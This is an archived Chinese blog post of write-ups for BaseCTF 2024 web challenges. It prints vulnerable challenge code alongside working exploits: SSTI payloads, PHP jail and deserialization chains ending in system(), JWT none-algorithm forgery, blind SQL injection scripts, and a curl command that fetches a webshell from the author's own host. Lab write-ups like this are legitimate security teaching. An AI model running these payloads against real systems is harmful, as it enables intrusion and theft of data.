---
title: BaseCTF-WEB部分题解
author: fffffilm
blog_name: fffffilm's learning
blog_url: http://fffffilm.top/
source_url: http://fffffilm.top/2024/09/15/BaseCTF-WEB%E9%83%A8%E5%88%86%E9%A2%98%E8%A7%A3
published_at: '2024-09-15'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags:
- web
summary: enjoy learning
license: 版权归原作者所有
content_hash: sha256:bbe2c021cfd61468a96dd3faab3bd44307c7c724ca08951734b817ecd44b4ee0
---

> **原文标题**：BaseCTF-WEB部分题解
> **作者 / 博客**：fffffilm（[fffffilm's learning](http://fffffilm.top/)）
> **原文链接**：<http://fffffilm.top/2024/09/15/BaseCTF-WEB%E9%83%A8%E5%88%86%E9%A2%98%E8%A7%A3>
> **发布日期**：2024-09-15 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

是新生赛，好耶。

差点AK了，唉。继续学习吧。

## [Week1]

### Aura 酱的礼物

题目直接给源码了。

```php
<?php
highlight_file(__FILE__);
// Aura 酱，欢迎回家~
// 这里有一份礼物，请你签收一下哟~
$pen = $_POST['pen'];
if (file_get_contents($pen) !== 'Aura')
{
    die('这是 Aura 的礼物，你不是 Aura！');
}

// 礼物收到啦，接下来要去博客里面写下感想哦~
$challenge = $_POST['challenge'];
if (strpos($challenge, 'http://jasmineaura.github.io') !== 0)
{
    die('这不是 Aura 的博客！');
}

$blog_content = file_get_contents($challenge);
if (strpos($blog_content, '已经收到Kengwang的礼物啦') === false)
{
    die('请去博客里面写下感想哦~');
}

// 嘿嘿，接下来要拆开礼物啦，悄悄告诉你，礼物在 flag.php 里面哦~
$gift = $_POST['gift'];
include($gift);
```

challenge的值必须以[http://jasmineaura.github.io开头。](http://jasmineaura.github.io开头./)

我们用HTTP基本身份认证的方式绕过。即`@`

先创建一个文件，里面写`已经收到Kengwang的礼物啦`。然后@后面接上我们自己的服务器ip即可。

![image-20240816113850065](./images/01.webp)

~~这个文件包含拿不到flag~~（用伪协议就可以了。我直接用php filter链打rce了。

## [Week3]

### 滤个不停

```php
<?php
highlight_file(__FILE__);
error_reporting(0);

$incompetent = $_POST['incompetent'];
$Datch = $_POST['Datch'];

if ($incompetent !== 'HelloWorld') {
    die('写出程序员的第一行问候吧！');
}

//这是个什么东东？？？
$required_chars = ['s', 'e', 'v', 'a', 'n', 'x', 'r', 'o'];
$is_valid = true;

foreach ($required_chars as $char) {
    if (strpos($Datch, $char) === false) {
        $is_valid = false;
        break;
    }
}

if ($is_valid) {

    $invalid_patterns = ['php://', 'http://', 'https://', 'ftp://', 'file://' , 'data://', 'gopher://'];

    foreach ($invalid_patterns as $pattern) {
        if (stripos($Datch, $pattern) !== false) {
            die('此路不通换条路试试?');
        }
    }

    include($Datch);
} else {
    die('文件名不合规 请重试');
}
?>
```

禁掉了很多伪协议，那利用filter链打rce就算了。并且要求datch里面包含[‘s’, ‘e’, ‘v’, ‘a’, ‘n’, ‘x’, ‘r’, ‘o’];这些字母。观察后发现这个可以拼成日志的路径。试一下后成功rce

![image-20240829102409131](./images/02.webp)

![image-20240829102924623](./images/03.webp)

### 玩原神玩的

```php
<?php
highlight_file(__FILE__);
error_reporting(0);

include 'flag.php';
if (sizeof($_POST['len']) == sizeof($array)) {
  ys_open($_GET['tip']);
} else {
  die("错了！就你还想玩原神？❌❌❌");
}

function ys_open($tip) {
  if ($tip != "我要玩原神") {
    die("我不管，我要玩原神！😭😭😭");
  }
  dumpFlag();
}

function dumpFlag() {
  if (!isset($_POST['m']) || sizeof($_POST['m']) != 2) {
    die("可恶的QQ人！😡😡😡");
  }
  $a = $_POST['m'][0];
  $b = $_POST['m'][1];
  if(empty($a) || empty($b) || $a != "100%" || $b != "love100%" . md5($a)) {
    die("某站崩了？肯定是某忽悠干的！😡😡😡");
  }
  include 'flag.php';
  $flag[] = array();
  for ($ii = 0;$ii < sizeof($array);$ii++) {
    $flag[$ii] = md5(ord($array[$ii]) ^ $ii);
  }

  echo json_encode($flag);
}
```

写个脚本爆破一下array数组长度

```python
import requests

url = "http://challenge.basectf.fun:33806"
max_len = 100

for len_size in range(1, max_len + 1):

    data = {}
    for i in range(len_size):
        data[f'len[{i}]'] = 'fffffilm'
    print(data)
    response = requests.post(url, data=data)
    print(f"尝试长度: {len_size}, 服务器响应: {response.text}")
```

![image-20240829123443060](./images/04.webp)

生成POST数组。

```php
<?php
$len_size = 45;
$query_string = '';
for ($i = 1; $i <= $len_size; $i++) {
    $query_string .= "len[$i]=1";
    if ($i < $len_size) {
        $query_string .= '&';
    }
}
echo $query_string;
?>
```

接着按要求传参即可

一个丑陋的python拿到flag每一位的md5

```python
import requests

url = ("http://challenge.basectf.fun:32374?tip=我要玩原神")

headers={

        "Content-Type": "application/x-www-form-urlencoded"
    }
data='len[1]=1&len[2]=1&len[3]=1&len[4]=1&len[5]=1&len[6]=1&len[7]=1&len[8]=1&len[9]=1&len[10]=1&len[11]=1&len[12]=1&len[13]=1&len[14]=1&len[15]=1&len[16]=1&len[17]=1&len[18]=1&len[19]=1&len[20]=1&len[21]=1&len[22]=1&len[23]=1&len[24]=1&len[25]=1&len[26]=1&len[27]=1&len[28]=1&len[29]=1&len[30]=1&len[31]=1&len[32]=1&len[33]=1&len[34]=1&len[35]=1&len[36]=1&len[37]=1&len[38]=1&len[39]=1&len[40]=1&len[41]=1&len[42]=1&len[43]=1&len[44]=1&len[45]=1&len[3]=2&m[0]=100%&m[1]=love100%2530bd7ce7de206924302499f197c7a966'
response = requests.post(url, data=data,headers=headers)
print(response.text)
```

![image-20240829134954107](./images/05.webp)

```
["3295c76acbf4caaed33c36b1b5fc2cb1","26657d5ff9020d2abefe558796b99584","73278a4a86960eeb576a8fd4c9ec6997","ec8956637a99787bd197eacd77acce5e","e2c420d928d4bf8ce0ff2ec19b371514","43ec517d68b6edd3015b3edc9a11367b","ea5d2f1c4608232e07d3aa3d998e5135","c8ffe9a587b126f152ed3d89a146b445","44f683a84163b3523afe57c2e008bc8c","f0935e4cd5920aa6c7c996a5ee53a70f","698d51a19d8a121ce581499d7b701668","2838023a778dfaecdc212708f721b788","5f93f983524def3dca464469d2cf9f3e","093f65e080a295f8076b1c5722a46aa2","44f683a84163b3523afe57c2e008bc8c","9f61408e3afb633e50cdf1b20de6f466","7f39f8317fbdb1988ef4c628eba02591","3416a75f4cea9109507cacd8e2f2aefc","6364d3f0f495b6ab9dcf8d3b5c6e0b01","6364d3f0f495b6ab9dcf8d3b5c6e0b01","5ef059938ba799aaa845e1c2e8a762bd","9f61408e3afb633e50cdf1b20de6f466","e369853df766fa44e1ed0ff613f563bd","1c383cd30b7c298ab50293adfecb7b18","d645920e395fedad7bbbed0eca3fe2e0","d645920e395fedad7bbbed0eca3fe2e0","b53b3a3d6ab90ce0268229151c9bde11","a0a080f42e6f13b3a2df133f073095dd","f7177163c833dff4b38fc8d2872f1ec6","ec5decca5ed3d6b8079e2e7e7bacc9f2","202cb962ac59075b964b07152d234b70","c0c7c76d30bd3dcaefc96f40275bdc0a","735b90b4568125ed6c3f678819b6e058","98f13708210194c475687be6106a3b84","b6d767d2f8ed5d21a44b0e5886680cb9","ea5d2f1c4608232e07d3aa3d998e5135","fc490ca45c00b1249bbe3554a4fdf6fb","7cbbc409ec990f19c78c75bd1e06f215","735b90b4568125ed6c3f678819b6e058","a3f390d88e4c41f2747bfa2f1b5f87db","70efdf2ec9b086079795c442636b55fb","fbd7939d674997cdb4692d34de8633c4","32bb90e8976aab5298d5da10fe66f21d","32bb90e8976aab5298d5da10fe66f21d","43ec517d68b6edd3015b3edc9a11367b"]
```

搓个爆破脚本。

```python
import hashlib

hashes = [
    "3295c76acbf4caaed33c36b1b5fc2cb1","26657d5ff9020d2abefe558796b99584","73278a4a86960eeb576a8fd4c9ec6997",
    "ec8956637a99787bd197eacd77acce5e","e2c420d928d4bf8ce0ff2ec19b371514","43ec517d68b6edd3015b3edc9a11367b",
    "ea5d2f1c4608232e07d3aa3d998e5135","c8ffe9a587b126f152ed3d89a146b445","44f683a84163b3523afe57c2e008bc8c",
    "f0935e4cd5920aa6c7c996a5ee53a70f","698d51a19d8a121ce581499d7b701668","2838023a778dfaecdc212708f721b788",
    "5f93f983524def3dca464469d2cf9f3e","093f65e080a295f8076b1c5722a46aa2","44f683a84163b3523afe57c2e008bc8c",
    "9f61408e3afb633e50cdf1b20de6f466","7f39f8317fbdb1988ef4c628eba02591","3416a75f4cea9109507cacd8e2f2aefc",
    "6364d3f0f495b6ab9dcf8d3b5c6e0b01","6364d3f0f495b6ab9dcf8d3b5c6e0b01","5ef059938ba799aaa845e1c2e8a762bd",
    "9f61408e3afb633e50cdf1b20de6f466","e369853df766fa44e1ed0ff613f563bd","1c383cd30b7c298ab50293adfecb7b18",
    "d645920e395fedad7bbbed0eca3fe2e0","d645920e395fedad7bbbed0eca3fe2e0","b53b3a3d6ab90ce0268229151c9bde11",
    "a0a080f42e6f13b3a2df133f073095dd","f7177163c833dff4b38fc8d2872f1ec6","ec5decca5ed3d6b8079e2e7e7bacc9f2",
    "202cb962ac59075b964b07152d234b70","c0c7c76d30bd3dcaefc96f40275bdc0a","735b90b4568125ed6c3f678819b6e058",
    "98f13708210194c475687be6106a3b84","b6d767d2f8ed5d21a44b0e5886680cb9","ea5d2f1c4608232e07d3aa3d998e5135",
    "fc490ca45c00b1249bbe3554a4fdf6fb","7cbbc409ec990f19c78c75bd1e06f215","735b90b4568125ed6c3f678819b6e058",
    "a3f390d88e4c41f2747bfa2f1b5f87db","70efdf2ec9b086079795c442636b55fb","fbd7939d674997cdb4692d34de8633c4",
    "32bb90e8976aab5298d5da10fe66f21d","32bb90e8976aab5298d5da10fe66f21d","43ec517d68b6edd3015b3edc9a11367b"
]
for index, char in enumerate(hashes):
    for flag_char in range(0, 256):
        if (hashlib.md5(str(flag_char).encode("UTF-8")).hexdigest()) == char:
            print(flag_char)
            break
```

![image-20240829142510136](./images/06.webp)

没注意到这是异或后的结果`$flag[$ii] = md5(ord($array[$ii]) ^ $ii)`

让gpt写一个解密吧。

```python
# 给定的 XOR 结果
xor_results = [66, 96, 113, 102, 71, 81, 64, 124, 62, 106, 111, 51, 110, 59, 62, 56, 61, 41, 32, 32, 118, 56, 34, 35, 40, 40, 55, 122, 44, 127, 123, 50, 67, 20, 22, 64, 65, 70, 67, 68, 17, 76, 72, 72, 81]

def decrypt_xor_results(xor_results):
    original_values = []

    for index, xor_value in enumerate(xor_results):
        # 恢复原始的 ASCII 码值
        original_ascii = xor_value ^ index
        original_values.append(original_ascii)

    return original_values

# 还原 ASCII 码值
original_ascii_values = decrypt_xor_results(xor_results)

# 打印结果
print("Original ASCII values:", original_ascii_values)
print("Original characters:", ''.join(chr(value) for value in original_ascii_values))
```

![image-20240902122351936](./images/07.webp)

### 复读机

题目是一个复读机。这种题目写多了自然而然会想到ssti，别问我为什么。

测试一下发现，waf的情况奇奇怪怪的。多次调试后，用fenjing解决。

读取到源码后才知道为什么waf很奇怪

`if '%' not in data and char_count(data,'{') == 1: return False`

这个直接返回False一开始让我以为都打不了了。但是多套几层{}{}又可以了。这也是调用里面`"flag":"BaseCTF{}{}"+payload`这样写的原因。

拿flag的payload

```
flag=Basectf{}{%set gl='_'~'_'~'g''lobals'~'_'~'_'%}{%set bu='_'~'_'~'b''uiltins'~'_'~'_'%}{%set im='_'~'_'~'import'~'_'~'_'%}{%set vs='OS'|lower%}{%set ca='%c%c%c%c%c%c%c'%(99,97,116,32,47,102,42)%}{%print g['p''op'][gl][bu][im](vs)['p''open'](ca)['read']()%}
```

反弹shell

没弹上，可能没出网？

```python
import functools
import time
import requests
from fenjing import exec_cmd_payload

url = "http://challenge.basectf.fun:48151/flag" #
@functools.lru_cache(1000)
def waf(payload: str): # 如果字符串s可以通过waf则返回True, 否则返回False
    time.sleep(0.1) # 防止请求发送过多
    print(payload)
    data={
        "flag":"BaseCTF{}{}"+payload
    }
    resp = requests.post(url,  timeout=10, data=data)
    print(resp.text)
    if "你想干嘛？ 杂鱼~ 杂鱼~" not in resp.text and "匹配" not in resp.text:
        return True
if __name__ == "__main__":
    shell_payload, will_print = exec_cmd_payload(
        waf, "cat /f*" )
    if not will_print:
        print("这个payload不会产生回显！")

    print(f"{shell_payload=}")
```

![image-20240829180906828](./images/08.webp)

源码如下：

```python
from flask import *

app = Flask(__name__)
app.config["SECRET_KEY"] = 'flag{SSTI_123456}'

def char_count(data,char):
    cnt = 0
    for i in data:
        if i == char:
            cnt += 1
    return cnt

def waf(data):
    if '%' not in data and char_count(data,'{') == 1:
        return False

    ban_list_string = ['class', 'base', 'mro', 'init', 'global', 'builtin', 'config', 'request', 'lipsum', 'cycler', 'url_for', 'os', 'pop', 'format', 'replace', 'reverse']
    ban_list_char = ['{{', '}}', '__', '.', '*', '+', '-', '/', '"', ':', '\\' ]

    for ban in ban_list_string:
        if ban in data:
            return True

    for ban in ban_list_char:
        if ban in data:
            return True

    return False

def check_balanced(string):
    stack = []
    matching_bracket = {'}': '{'}
    for char in string:
        if char in matching_bracket.values():
            stack.append(char)
        elif char in matching_bracket.keys():
            if stack and stack[-1] == matching_bracket[char]:
                stack.pop()
            else:
                return False
    return len(stack) == 0

def check_header(data):
    try:
        data = data.split('{')[0]
        headers = ['BaseCTF']
        for header in headers:
            if header.upper() == data.upper():
                return False
        return True
    except:
        return True

@app.route("/")
def index():
    return render_template('index.html')

@app.route("/flag", methods=["POST"])
def check_flag():
    flag = request.form.get("flag")
    print(flag)
    if flag == None:
        return 'BaseCTF{fake_flag}'
    else:
        if check_header(flag):
            return "flag 头是 BaseCTF 或 flag"
        if not check_balanced(flag):
            return '括号不匹配哦~'
        if waf(flag):
            return "你想干嘛？ 杂鱼~ 杂鱼"
        return render_template_string(flag)
```

### ez_php_jail

```php
<?php
highlight_file(__FILE__);
error_reporting(0);
include("hint.html");
$Jail = $_GET['Jail_by.Happy'];

if($Jail == null) die("Do You Like My Jail?");

function Like_Jail($var) {
    if (preg_match('/(`|\$|a|c|s|require|include)/i', $var)) {
        return false;
    }
    return true;
}

if (Like_Jail($Jail)) {
    eval($Jail);
    echo "Yes! you escaped from the jail! LOL!";
} else {
    echo "You will Jail in your life!";
}
echo "\n";

// 在HTML解析后再输出PHP源代码

?>
```

第一次写php的jail。过滤了$,a,c,s以及几个函数

我们可以利用highlight_file来查看文件内容。但是这里a被过滤掉了，利用glob配合通配符寻找文件。并且这里[0]来表明是查看匹配到的第一个文件，也就是我们的flag。否则是不会返回内容的。

```
Jail[by.Happy=highlight_file(glob("/fl*")[0]);
```

![image-20240902115429025](./images/09.webp)

## [Week4]

### flag直接读取不就行了？

```php
<?php
highlight_file('index.php');
# 我把flag藏在一个secret文件夹里面了，所以要学会遍历啊~
error_reporting(0);
$J1ng = $_POST['J'];
$Hong = $_POST['H'];
$Keng = $_GET['K'];
$Wang = $_GET['W'];
$dir = new $Keng($Wang);
foreach($dir as $f) {
  echo($f . '<br>');
}
echo new $J1ng($Hong);
?>
```

直接利用php原生类就好了。

![image-20240905134517122](./images/10.webp)

### 圣钥之战1.0

访问read路由拿到源码

```python
from flask import Flask,request
import json

app = Flask(__name__)

def merge(src, dst):
    for k, v in src.items():
        if hasattr(dst, '__getitem__'):
            if dst.get(k) and type(v) == dict:
                merge(v, dst.get(k))
            else:
                dst[k] = v
        elif hasattr(dst, k) and type(v) == dict:
            merge(v, getattr(dst, k))
        else:
            setattr(dst, k, v)

def is_json(data):
    try:
        json.loads(data)
        return True
    except ValueError:
        return False

class cls():
    def __init__(self):
        pass

instance = cls()

@app.route('/', methods=['GET', 'POST'])
def hello_world():
    return open('/static/index.html', encoding="utf-8").read()

@app.route('/read', methods=['GET', 'POST'])
def Read():
    file = open(__file__, encoding="utf-8").read()
    return f"J1ngHong说：你想read flag吗？
那么圣钥之光必将阻止你！
但是小小的源码没事，因为你也读不到flag(乐)
{file}
"

@app.route('/pollute', methods=['GET', 'POST'])
def Pollution():
    if request.is_json:
        merge(json.loads(request.data),instance)
    else:
        return "J1ngHong说：钥匙圣洁无暇，无人可以污染！"
    return "J1ngHong说：圣钥暗淡了一点，你居然污染成功了？"

if __name__ == '__main__':
    app.run(host='0.0.0.0',port=80)
```

python原型链污染

把file改成/flag然后访问read路由即可

![image-20240905140203499](./images/11.webp)

![image-20240905140231567](./images/12.webp)

### No JWT

```python
from flask import Flask, request, jsonify
import jwt
import datetime
import os
import random
import string

app = Flask(__name__)

# 随机生成 secret_key
app.secret_key = ''.join(random.choices(string.ascii_letters + string.digits, k=16))

# 登录接口
@app.route('/login', methods=['POST'])
def login():
    data = request.json
    username = data.get('username')
    password = data.get('password')

    # 其他用户都给予 user 权限
    token = jwt.encode({
            'sub': username,
            'role': 'user',  # 普通用户角色
            'exp': datetime.datetime.utcnow() + datetime.timedelta(hours=1)
        }, app.secret_key, algorithm='HS256')
    return jsonify({'token': token}), 200

# flag 接口
@app.route('/flag', methods=['GET'])
def flag():
    token = request.headers.get('Authorization')

    if token:
        try:
            decoded = jwt.decode(token.split(" ")[1], options={"verify_signature": False, "verify_exp": False})
            # 检查用户角色是否为 admin
            if decoded.get('role') == 'admin':
                with open('/flag', 'r') as f:
                    flag_content = f.read()
                return jsonify({'flag': flag_content}), 200
            else:
                return jsonify({'message': 'Access denied: admin only'}), 403

        except FileNotFoundError:
            return jsonify({'message': 'Flag file not found'}), 404
        except jwt.ExpiredSignatureError:
            return jsonify({'message': 'Token has expired'}), 401
        except jwt.InvalidTokenError:
            return jsonify({'message': 'Invalid token'}), 401
    return jsonify({'message': 'Token is missing'}), 401

if __name__ == '__main__':
    app.run(debug=True)
```

题目给了源码，发现只有jwt里面role为admin就可以拿flag了，key是16位的，爆破不太现实。注意到解码JWT的时候`options={"verify_signature": False, "verify_exp": False}`没有对签名算法做验证。直接伪造即可。也就是将签名算法改成none，再将role改为admin

![image-20240906162253818](./images/13.webp)

![image-20240906162142640](./images/14.webp)

这里`token.split(" ")[1]`也就是取空格后的第一部分数据。

![image-20240906162118263](./images/15.webp)

### only one sql

```php
<?php
highlight_file(__FILE__);
$sql = $_GET['sql'];
if (preg_match('/select|;|@|\n/i', $sql)) {
    die("你知道的，不可能有sql注入");
}
if (preg_match('/"|\$|`|\\\\/i', $sql)) {
    die("你知道的，不可能有RCE");
}
//flag in ctf.flag
$query = "mysql -u root -p123456 -e \"use ctf;select '没有select，让你执行一句又如何';" . $sql . "\"";
system($query);
```

利用update和REGEXP进行时间盲注，可能会因为网络原因报错，多跑几次就好了

```python
import requests
import time

url = 'http://challenge.basectf.fun:47649'
flag = ''
strings = '0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ-{}'
for i in range(1, 100):
        for char in strings:
            payload="UPDATE flag SET id = 'fffffilm' WHERE data REGEXP '^Basectf' AND IF(data REGEXP '^{}',sleep(1), 1)".format((flag+char))
            params={
                "sql":payload
            }
            print(payload)
            time.sleep(0.05)
            start_time = time.time()
            rs = requests.get(url,params=params)
            end_time = time.time()
            if end_time - start_time > 1:
                flag += char
                print(flag)
                break
            elif len(flag)>44:
                print(flag[:1]+flag[1:4].lower()+flag[4:7]+flag[7:].lower())
                exit()
```

![image-20240919224824549](./images/16.webp)

## [Fin]

### Back to the future

描述：`本题理论不需要扫描器`

我们试着随便在url后面跟点什么，发现直接给phpinfo()了。但是还是没什么思路，再想一想描述，访问robots.txt发现了信息。

![image-20240911135345648](./images/17.webp)

![image-20240911135330397](./images/18.webp)

感觉是git泄露，题目叫back to the future，也有让我们看git的记录的意思，一切都对上了。

用这个[gakki429/Git_Extract](https://github.com/gakki429/Git_Extract)拿到了flag

![image-20240911141325406](./images/19.webp)

![image-20240911141413716](./images/20.webp)

所以phpinfo()是干扰项？

### RCE or Sql Inject

```php
<?php
highlight_file(__FILE__);
$sql = $_GET['sql'];
if (preg_match('/se|ec|;|@|del|into|outfile/i', $sql)) {
    die("你知道的，不可能有sql注入");
}
if (preg_match('/"|\$|`|\\\\/i', $sql)) {
    die("你知道的，不可能有RCE");
}
$query = "mysql -u root -p123456 -e \"use ctf;select 'ctfer! You can\\'t succeed this time! hahaha'; -- " . $sql . "\"";
system($query);
```

hint：

> R! C! E!
>
> mysql远程连接和命令行操作是不是有些区别呢
>
> 输个问号看看?

相比上一道题多过滤了se，ec，del，into，outfile。但是把换行放出来了。并且题目的语句多了个注释在末尾。

由于过滤了se，所以sql注入不太可能了。(可能存在我不知道的方法？

那就顺着题目意思来，先换行逃过注释，然后一个?也就是`sql=%0a?`

![image-20240911144804951](./images/21.webp)

那很明显了，通过system执行命令嘛。但是根目录没有flag，估计在数据库里面。

发现靶机出网

![image-20240911150432346](./images/22.webp)

那下一个shell进来好了

`http://challenge.basectf.fun:24185/?sql=%0asystem curl fffffilm.top/1.txt -o fffffilm.php`

成功拿到flag。

![image-20240911150605631](./images/23.webp)

### Sql Inject or RCE

```php
<?php
highlight_file(__FILE__);
$sql = $_GET['sql'];
if (preg_match('/se|ec|st|;|@|delete|into|outfile/i', $sql)) {
    die("你知道的，不可能有sql注入");
}
if (preg_match('/"|\$|`|\\\\/i', $sql)) {
    die("你知道的，不可能有RCE");
}
$query = "mysql -u root -p123456 -e \"use ctf;select 'ctfer! You can\\'t succeed this time! hahaha'; -- " . $sql . "\"";
system($query);
```

相比上一题多过滤了st，并且del换成了delete。所以关键点会在del上吗~~（存疑，~~确信

发现mysql的内置命令里面有一条正好和del有关`delimiter`。感觉是通过这个改变结束符，来绕过;打一个堆叠。成功哩，delimiter本身的用法就是不加;结束符的，所以我们加一个换行在后面，就可以成功改变结束符来打堆叠了。

最后利用handler读取即可。

如下：

![image-20240914211214907](./images/24.webp)

### 1z_php

```php
<?php
highlight_file('index.php');
# 我记得她...好像叫flag.php吧？
$emp=$_GET['e_m.p'];
$try=$_POST['try'];
if($emp!="114514"&&intval($emp,0)===114514)
{
    for ($i=0;$i<strlen($emp);$i++){
        if (ctype_alpha($emp[$i])){
            die("你不是hacker？那请去外场等候！");
        }
    }
    echo "只有真正的hacker才能拿到flag！"."<br>";

    if (preg_match('/.+?HACKER/is',$try)){
        die("你是hacker还敢自报家门呢？");
    }
    if (!stripos($try,'HACKER') === TRUE){
        die("你连自己是hacker都不承认，还想要flag呢？");
    }

    $a=$_GET['a'];
    $b=$_GET['b'];
    $c=$_GET['c'];
    if(stripos($b,'php')!==0){
        die("收手吧hacker，你得不到flag的！");
    }
    echo (new $a($b))->$c();
}
else
{
    die("114514到底是啥意思嘞？。？");
}
# 觉得困难的话就直接把shell拿去用吧，不用谢~
$shell=$_POST['shell'];
eval($shell);
?>
```

~~php没有难题~~

给了一个eval，但是前面直接进`die()`了，还是利用不了。那我们先看前面的。

intval（$value,$base）当base为0时，会检测value的格式来决定使用的进制。传16进制满足第一个if，也就是：`e[m.p=0x1bf52`

再下面又有一个ctype_alpha函数,**ctype_alpha** — 做纯字符检测。——如果在当前语言环境中 `text` 里的每个字符都是一个字母，那么就返回**`true`**，反之则返回**`false`**。

那用8进制好了，`e[m.p=0337522`

接下来是

```php
if (preg_match('/.+?HACKER/is',$try)){
    die("你是hacker还敢自报家门呢？");
  }
  if (!stripos($try,'HACKER') === TRUE){
    die("你连自己是hacker都不承认，还想要flag呢？");
  }
```

利用正则回溯绕过。

然后是

```php
if(stripos($b,'php')!==0){
        die("收手吧hacker，你得不到flag的！");
    }
    echo (new $a($b))->$c();
```

b要以php开头，用SplFileObject配合php伪协议即可，并且c是toString方法打印结果。

![image-20240912143611703](./images/25.webp)

或者利用webshell直接拿flag也行

exp

```python
import requests
url="http://challenge.basectf.fun:39005"
#请自行更换伪协议，我这里只是为了展示能读到flag才用的这个。
parms={
    "e[m.p":"0337522",
    "a" : "SplFileObject",
    "b" : "php://filter/read=convert.iconv.ASCII.UCS-2BE/resource=flag.php",
    "c" : "__toString"

}
data={
    'try':'very'*250001 +'HACKER',
    'shell':'system("whoami");'
}
r=requests.post(url,data=data,params=parms)
print(r.text)
print(r.url)
```

### ez_php

```php
<?php
highlight_file(__file__);
function substrstr($data)
{
    $start = mb_strpos($data, "[");
    $end = mb_strpos($data, "]");
    return mb_substr($data, $start + 1, $end - 1 - $start);
}

class Hacker{
    public $start;
    public $end;
    public $username="hacker";
    public function __construct($start){
        $this->start=$start;
    }
    public function __wakeup(){
        $this->username="hacker";
        $this->end = $this->start;
    }

    public function __destruct(){
        if(!preg_match('/ctfer/i',$this->username)){
            echo 'Hacker！';
        }
    }
}

class C{
    public $c;
    public function __toString(){
        $this->c->c();
        return "C";
    }
}

class T{
    public $t;
    public function __call($name,$args){
        echo $this->t->t;
    }
}
class F{
    public $f;
    public function __get($name){
        return isset($this->f->f);
    }

}
class E{
    public $e;
    public function __isset($name){
        ($this->e)();
    }

}
class R{
    public $r;

    public function __invoke(){
        eval($this->r);
    }
}

if(isset($_GET['ez_ser.from_you'])){
    $ctf = new Hacker('{{{'.$_GET['ez_ser.from_you'].'}}}');
    if(preg_match("/\[|\]/i", $_GET['substr'])){
        die("NONONO!!!");
    }
    $pre = isset($_GET['substr'])?$_GET['substr']:"substr";
    $ser_ctf = substrstr($pre."[".serialize($ctf)."]");
    $a = unserialize($ser_ctf);
    throw new Exception("杂鱼~杂鱼~");
}
```

简单看了一下，考点是引用，字符串逃逸和一个GC回收

先把反序列化部分写出来，pop链很简单。

```
destruct->toString->call->get->isset->invoke
```

但是wake_up绕不过，~~可能需要利用`$this->end = $this->start;`（存疑~~

注意到__wakeup里面对end进行了赋值，且wakeup方法内只对username的值进行了改变，start的值始终是由我们决定的。

那我们让start的值为POP链，再利用引用使得end和username的值一致，username的值改变后也可以通过`$this->end = $this->start`变成我们的pop链。用一个gif图展示一下过程。

![image-20240914152832623](./images/26.gif)

接下来就是字符串逃逸，[mb_strpos与mb_substr执行差异导致的漏洞](https://www.cnblogs.com/gxngxngxn/p/18187578)，感觉gxn师傅讲的挺好的，可以看他的文章了解一下。

逃逸多少字符懒得算了，只要把start前面的都删掉，留下O开头的数据就行。一直加%f0直到O被删掉，再加%9f把O找回来即可。

然后再删去末尾的四个}}}}来破坏序列化字符串结构，利用fast destruct逃脱异常。

```
ez[ser.from_you=O:6:"Hacker":3:{s:3:"end";N;s:8:"username";R:2;s:5:"start";O:1:"C":1:{s:1:"c";O:1:"T":1:{s:1:"t";O:1:"F":1:{s:1:"f";O:1:"E":1:{s:1:"e";O:1:"R":1:{s:1:"r";s:18:"system("cat /f*");";}}
&substr=%f0%f0%f0%f0%f0%f0%f0%f0%f0%f0%f0%f0%f0%f0%f0%f0%f0%f0%f0%f0%f0%f0%f0%f0%f0%f0%f0%f0%f0%f0%f0%f0%f0%f0%f0%f0%f0%f0%f0%f0f0%f0%f0%f0f0%f0%f0%f0%f0%f0%9f
```

![image-20240914152832623](./images/27.webp)

EXP

```php
<?php

class Hacker{
    public $end;
    public $username;
    public $start;

    public function __construct(){
        $this->end = &$this->username;
    }
}

class C{
    public $c;

}

class T{
    public $t;

}
class F{
    public $f;

}
class E{
    public $e;

}
class R{
    public $r;

}

$hacker=new Hacker();
$hacker->start=new C();
$hacker->start->c=new T();
$hacker->start->c->t=new F();
$hacker->start->c->t->f=new E();
$hacker->start->c->t->f->e=new R();
$hacker->start->c->t->f->e->r='system("whoami");';
echo serialize($hacker);
```

### Jinja Mark

index路由，post传参lucky_number=5346,（这个数字直接用的lucky number题目给的）拿到原型链污染的源码

```python
BLACKLIST_IN_index = ['{','}']
def merge(src, dst):
    for k, v in src.items():
        if hasattr(dst, '__getitem__'):
            if dst.get(k) and type(v) == dict:
                merge(v, dst.get(k))
            else:
                dst[k] = v
        elif hasattr(dst, k) and type(v) == dict:
            merge(v, getattr(dst, k))
        else:
            setattr(dst, k, v)
@app.route('/magic',methods=['POST', 'GET'])
def pollute():
    if request.method == 'POST':
        if request.is_json:
            merge(json.loads(request.data), instance)
            return "这个魔术还行吧"
        else:
            return "我要json的魔术"
    return "记得用POST方法把魔术交上来"
```

flag路由是ssti，但是一出现{或}就跳转了。估计上面的黑名单就用在这里，污染掉黑名单之后就可以ssti了。

![image-20240912115629329](./images/28.webp)

可以看到的确没有过滤了。

![image-20240912115420484](./images/29.webp)

随便找个payload打

```python
{% for c in [].__class__.__base__.__subclasses__() %}{% if c.__name__=='catch_warnings' %}{{c.__init__.__globals__['__builtins__'].eval("__import__('os').popen('cat /f*').read()")}}{% endif %}{% endfor %}
```

![image-20240912115542568](./images/30.webp)

### Lucky Number

![image-20240912162730635](./images/31.webp)

题目信息差不多，但是这道题一开始没给ssti打，而是多了一个`result = heaven.create()`

和heaven.py

```python
def create(kon="Kon", pure="Pure", *, confirm=False):
    if confirm and "lucky_number" not in create.__kwdefaults__:
        return {"message": "嗯嗯，我已经知道你要创造东西了，但是你怎么不告诉我要创造什么？", "lucky_number": "nope"}
    if confirm and "lucky_number" in create.__kwdefaults__:
        return {"message": "这是你的lucky_number，请拿好，去/check下检查一下吧", "lucky_number": create.__kwdefaults__["lucky_number"]}

    return {"message": "你有什么想创造的吗？", "lucky_number": "nope"}
```

hint：但是听说在heaven中有一种create方法，配合`__kwdefaults__`可以创造出任何事物，

污染confirm为true，以及lucky_number为5346（这里lucky_number要是字符而不是数字，难绷

![image-20240912171927226](./images/32.webp)

![image-20240912172018651](./images/33.webp)

和上题同样的payload

```python
{% for c in [].__class__.__base__.__subclasses__() %}{% if c.__name__=='catch_warnings' %}{{c.__init__.__globals__['__builtins__'].eval("__import__('os').popen('cat /f*').read()")}}{% endif %}{% endfor %}
```

![image-20240912172230556](./images/34.webp)

### Just Readme

```php
<?php
echo file_get_contents($_POST['file']);
```

直接打CVE-2024-2961就行

